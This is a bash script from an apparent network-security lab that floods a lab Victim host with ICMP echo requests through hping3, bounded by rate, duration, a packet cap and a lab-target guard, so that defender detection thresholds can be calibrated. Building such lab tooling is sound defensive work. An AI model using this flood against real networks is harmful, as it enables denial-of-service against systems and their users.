#!/usr/bin/env bash
# ICMP flood from the Attacker against a lab Victim, for threshold calibration.
#
# Sends ICMP echo requests from this host's real source IP, bounded by
# --duration and rate-limited by --rate, so it stays inside the virtual switch.
#
# Usage:
#   sudo ./icmp_flood.sh [--target IP] [--rate PPS] [--duration SEC]
#
#   --target    lab Victim IP        (default 192.168.56.20)
#   --rate      packets per second   (default 2000)
#   --duration  seconds to run       (default 10)

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=common.sh
source "$HERE/common.sh"

TARGET="$LAB_VICTIM_DEFAULT"
RATE=2000
DURATION=10

while [[ $# -gt 0 ]]; do
    case "$1" in
        --target)   req2 "$@"; TARGET="$2"; shift 2 ;;
        --rate)     req2 "$@"; RATE="$2"; shift 2 ;;
        --duration) req2 "$@"; DURATION="$2"; shift 2 ;;
        -h|--help)  grep '^#' "$0" | sed 's/^# \{0,1\}//'; exit 0 ;;
        *) die "unknown option '$1' (try --help)" ;;
    esac
done

need_root
require_cmd hping3
lab_guard "$TARGET"

# Validate rate/duration and set INTERVAL_US + COUNT. Two independent bounds:
# --duration (timeout) and a hard packet ceiling (-c rate*duration). Whichever
# is hit first stops the run.
validate_flood_bounds "$RATE" "$DURATION"
info "ICMP flood: $TARGET, ~${RATE} pkt/s for ${DURATION}s (<= ${COUNT} packets)"
timeout "$DURATION" hping3 --icmp -i "u${INTERVAL_US}" -c "$COUNT" "$TARGET" || true

info "done. Capture is on the Defender; see scripts/attacks/capture.sh."
